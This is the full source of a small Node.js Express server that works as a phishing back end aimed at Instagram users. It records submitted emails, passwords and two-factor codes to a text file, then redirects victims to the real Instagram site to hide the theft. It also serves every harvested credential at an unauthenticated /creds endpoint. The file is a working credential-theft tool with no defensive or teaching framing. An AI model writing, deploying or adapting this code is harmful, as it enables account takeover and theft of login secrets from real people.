const express = require("express");
const fs = require("fs");
const app = express();

app.use(express.urlencoded({ extended: true }));
app.use(express.static("public"));

const log = (s) => { console.log(s); fs.appendFileSync("creds.txt", s + "\n"); };

app.post("/login", (req, res) => {
  const { email, password } = req.body;
  log(`${new Date().toISOString()} | PASS | ${email} | ${password}`);
  res.redirect("/code");
});

app.get("/code", (req, res) => res.sendFile(__dirname + "/public/code.html"));

app.post("/code", (req, res) => {
  const { code } = req.body;
  log(`${new Date().toISOString()} | 2FA  | ${code}`);
  res.redirect("https://www.instagram.com/");
});

app.get("/creds", (req, res) => {
  const data = fs.existsSync("creds.txt") ? fs.readFileSync("creds.txt", "utf8") : "nothing yet";
  res.type("text/plain").send(data);
});

app.listen(process.env.PORT || 3000);
